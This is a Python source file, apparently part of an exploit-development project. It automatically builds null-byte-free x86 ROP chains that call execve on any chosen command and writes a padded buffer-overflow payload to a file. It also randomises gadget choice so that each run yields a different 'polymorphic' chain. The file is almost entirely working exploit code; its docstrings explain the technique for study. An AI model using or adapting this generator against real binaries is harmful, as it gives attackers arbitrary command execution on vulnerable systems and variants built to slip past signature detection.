"""
M2: build_execve_chain(binary, command, data_addr, rng=None, trace=None)

Builds a no-null-byte ROP chain calling execve(argv[0], argv, NULL)
for an arbitrary, runtime-supplied command line, writing the strings
and pointer array into an arbitrary, runtime-supplied .data address.

Technique studied from ROPgadget's own --ropchain implementation
(ropgadget/ropchain/arch/ropmakerx86.py, Salwan 2014): never push a
literal null dword onto the stack. Any all-zero word needed in memory
is produced at runtime with xor reg,reg and written out, never popped
as a literal.

Where several of the registers we need to set (ebx, ecx, edx) are
always popped together by the same gadget on a given binary, we set
them all in one call to that gadget, rather than with separate pop
gadgets that risk clobbering each other's side effects. If no such
combined gadget exists, we fall back to separate gadgets chosen to
avoid disturbing a register already set earlier in the sequence.

envp is set by pointing edx at a null dword already written in memory
(the argv array's own NULL terminator) rather than needing a dedicated
"xor edx,edx" gadget: a pointer to an empty, NULL-terminated envp array
is just as valid as passing NULL itself.

M8 (polymorphic chains): every point where more than one gadget, byte
value, or filler value would functionally work now picks randomly among
the valid candidates via an injected random.Random instance, instead of
always taking the first/shortest option. Pass an explicit rng (e.g.
random.Random(seed)) for a reproducible variant; omit it for a fresh,
genuinely random one each call. This changes *which* valid chain gets
built, never *whether* it's valid.

Two classes of candidate are excluded before random selection ever sees
them, both found empirically once polymorphism started drawing from the
full candidate pool instead of always taking the first/shortest option:

  - Segment registers (cs/ss/ds/es/fs/gs): popping one isn't like popping
    a GPR -- the CPU validates the popped value as a segment selector,
    and an arbitrary junk value (exactly what an unused slot in a
    multi-pop gadget gets filled with) reliably faults. Confirmed via
    corefile EIP landing exactly on the pop-es instruction's own address.

  - One specific xor_self candidate (see _KNOWN_BAD_GADGETS below): looks
    like a clean "xor eax,eax; ret" to the backward-scan gadget finder,
    but every chain that used it failed, while every other xor_self
    candidate for 'eax' succeeded (confirmed via src/correlate.py running
    all 40 evaluation seeds). Likely the same general class of bug as
    the segment-register case -- an unintended-instruction false
    positive -- just not isolable by a simple register-name check, so
    it's excluded by address directly instead.

Pass trace=[] to get back, in order, (role, gadget-or-addr-list) pairs
recording exactly what was picked for every role -- for debugging a
specific failing variant.
"""
import random
import struct
from pwn import ELF
from gadgets import find_gadgets


class ChainError(Exception):
    pass


_SEGMENT_REGS = frozenset({'cs', 'ss', 'ds', 'es', 'fs', 'gs'})

_KNOWN_BAD_GADGETS = frozenset({0x08085900})


def _has_null_byte(n):
    return b'\x00' in struct.pack('<I', n & 0xffffffff)


def _rand_nonzero_bytes(rng, n):
    """n random bytes, each 1..255 -- never 0x00, so this is always safe
    to use anywhere a filler value is written into a payload that must
    stay null-byte-free."""
    return bytes(rng.randint(1, 255) for _ in range(n))


def _pick_all(gadget_list, **filters):
    return [
        g for g in gadget_list
        if g.get('addr') not in _KNOWN_BAD_GADGETS
        and all(g.get(k) == v for k, v in filters.items())
    ]


def _pick_random(gadget_list, rng, **filters):
    candidates = _pick_all(gadget_list, **filters)
    return rng.choice(candidates) if candidates else None


def _find_pop_seq_candidates(popn, reg, avoid=frozenset()):
    out = []
    for g in popn:
        if reg not in g['regs']:
            continue
        if _SEGMENT_REGS & set(g['regs']):
            continue
        if any(r in avoid for r in g['regs'] if r != reg):
            continue
        out.append(g)
    return out


def _find_pop_seq(popn, reg, rng, avoid=frozenset()):
    candidates = _find_pop_seq_candidates(popn, reg, avoid=avoid)
    return rng.choice(candidates) if candidates else None


def _find_pop_seq_for_all_candidates(popn, regs_needed):
    needed = set(regs_needed)
    return [
        g for g in popn
        if needed.issubset(set(g['regs'])) and not (_SEGMENT_REGS & set(g['regs']))
    ]


def _find_pop_seq_for_all(popn, regs_needed, rng):
    candidates = _find_pop_seq_for_all_candidates(popn, regs_needed)
    return rng.choice(candidates) if candidates else None


def _emit_pop_seq_multi(parts, popn_entry, value_map, rng):
    parts.append(struct.pack('<I', popn_entry['addr']))
    for reg in popn_entry['regs']:
        if reg in value_map:
            v = value_map[reg]
            if _has_null_byte(v):
                raise ChainError(f"value 0x{v:08x} being popped contains a null byte")
            parts.append(struct.pack('<I', v))
        else:
            parts.append(_rand_nonzero_bytes(rng, 4))


def _emit_pop_seq(parts, popn_entry, target_reg, value, rng):
    _emit_pop_seq_multi(parts, popn_entry, {target_reg: value}, rng)


def _usable_write_gadgets(gadgets):
    """Every write gadget for which at least one valid pop_dst, pop_src
    (not clobbering dst) and xor_src candidate exists -- the full usable
    set, not just the first one found."""
    usable = []
    for w in gadgets['write']:
        pop_dst_candidates = _find_pop_seq_candidates(gadgets['popn'], w['dst'])
        pop_src_candidates = _find_pop_seq_candidates(gadgets['popn'], w['src'], avoid={w['dst']})
        xor_src_candidates = _pick_all(gadgets['xor_self'], reg=w['src'])
        if pop_dst_candidates and pop_src_candidates and xor_src_candidates:
            usable.append((w, pop_dst_candidates, pop_src_candidates, xor_src_candidates))
    return usable


def _pick_write_gadget(gadgets, rng):
    usable = _usable_write_gadgets(gadgets)
    if not usable:
        raise ChainError("no usable write-what-where gadget found")
    w, pop_dst_c, pop_src_c, xor_src_c = rng.choice(usable)
    return w, rng.choice(pop_dst_c), rng.choice(pop_src_c), rng.choice(xor_src_c)


def build_execve_chain(binary_path, command, data_addr, rng=None, trace=None):
    if rng is None:
        rng = random.Random()

    if isinstance(command, str):
        command = command.encode()
    argv_tokens = command.split(b' ')
    if any(len(t) == 0 for t in argv_tokens):
        raise ChainError("command must not have repeated/leading/trailing spaces")

    elf = ELF(binary_path, checksec=False)
    gadgets = find_gadgets(elf)

    write, pop_dst, pop_src, xor_src = _pick_write_gadget(gadgets, rng)
    xor_eax = _pick_random(gadgets['xor_self'], rng, reg='eax')
    inc_eax = rng.choice(gadgets['inc_eax']) if gadgets['inc_eax'] else None
    int80 = rng.choice(gadgets['int80']) if gadgets['int80'] else None

    if trace is not None:
        trace.append(('write', write))
        trace.append(('pop_dst', pop_dst))
        trace.append(('pop_src', pop_src))
        trace.append(('xor_src', xor_src))
        trace.append(('xor_eax', xor_eax))
        trace.append(('int80', int80))

    combo = _find_pop_seq_for_all(gadgets['popn'], {'ebx', 'ecx', 'edx'}, rng)
    pop_ebx = pop_ecx = pop_edx_final = None
    if not combo:
        pop_ebx = _find_pop_seq(gadgets['popn'], 'ebx', rng)
        pop_ecx = _find_pop_seq(gadgets['popn'], 'ecx', rng, avoid={'ebx'})
        pop_edx_final = _find_pop_seq(gadgets['popn'], 'edx', rng, avoid={'ebx', 'ecx'})

    if trace is not None:
        if combo:
            trace.append(('combo', combo))
        else:
            trace.append(('pop_ebx', pop_ebx))
            trace.append(('pop_ecx', pop_ecx))
            trace.append(('pop_edx', pop_edx_final))

    missing = [name for name, g in [
        ('xor eax,eax', xor_eax),
        ('inc eax', inc_eax), ('int 0x80', int80),
    ] if not g]
    if not combo and not (pop_ebx and pop_ecx and pop_edx_final):
        missing.append('a way to set ebx, ecx and edx without clobbering each other')
    if missing:
        raise ChainError(f"missing required gadget(s): {', '.join(missing)}")

    parts = []

    def emit_write(dest_addr, value_bytes=None, zero=False):
        if _has_null_byte(dest_addr):
            raise ChainError(f"destination address 0x{dest_addr:08x} contains a null byte")
        _emit_pop_seq(parts, pop_dst, write['dst'], dest_addr, rng)
        if zero:
            parts.append(struct.pack('<I', xor_src['addr']))
        else:
            value = struct.unpack('<I', value_bytes)[0]
            if _has_null_byte(value):
                raise ChainError(f"value 0x{value:08x} being written contains a null byte")
            _emit_pop_seq(parts, pop_src, write['src'], value, rng)
        parts.append(struct.pack('<I', write['addr']))

    addr = data_addr
    token_addrs = []
    for tok in argv_tokens:
        token_addrs.append(addr)
        i = 0
        while i < len(tok):
            chunk = tok[i:i + 4]
            if len(chunk) < 4:
                chunk = chunk + _rand_nonzero_bytes(rng, 4 - len(chunk))
            emit_write(addr, chunk)
            addr += 4
            i += 4
        term_addr = token_addrs[-1] + len(tok)
        emit_write(term_addr, zero=True)
        addr = term_addr + 4

    argv_array_addr = addr
    for ta in token_addrs:
        emit_write(addr, struct.pack('<I', ta))
        addr += 4
    envp_zero_addr = addr          # this dword holds 0 -- reuse it as envp
    emit_write(addr, zero=True)
    addr += 4

    if combo:
        _emit_pop_seq_multi(parts, combo, {
            'ebx': token_addrs[0],
            'ecx': argv_array_addr,
            'edx': envp_zero_addr,
        }, rng)
    else:
        _emit_pop_seq(parts, pop_ebx, 'ebx', token_addrs[0], rng)
        _emit_pop_seq(parts, pop_ecx, 'ecx', argv_array_addr, rng)
        _emit_pop_seq(parts, pop_edx_final, 'edx', envp_zero_addr, rng)

    parts.append(struct.pack('<I', xor_eax['addr']))              # eax = 0
    inc_eax_choices = []
    for _ in range(11):                                           # eax = 11 (execve)
        g = rng.choice(gadgets['inc_eax'])
        inc_eax_choices.append(g['addr'])
        parts.append(struct.pack('<I', g['addr']))
    if trace is not None:
        trace.append(('inc_eax_x11', inc_eax_choices))
    parts.append(struct.pack('<I', int80))                        # syscall

    return b''.join(parts)


if __name__ == '__main__':
    import sys
    from offset_finder import find_offset

    binary, command, data_addr_hex = sys.argv[1], sys.argv[2], sys.argv[3]
    data_addr = int(data_addr_hex, 16)
    seed = int(sys.argv[4]) if len(sys.argv) > 4 else None

    offset = find_offset(binary)
    rng = random.Random(seed) if seed is not None else None
    chain = build_execve_chain(binary, command, data_addr, rng=rng)
    payload = b'A' * offset + chain

    with open('exploit_payload', 'wb') as f:
        f.write(payload)

    print(f"offset={offset}, chain={len(chain)} bytes, written to ./exploit_payload")
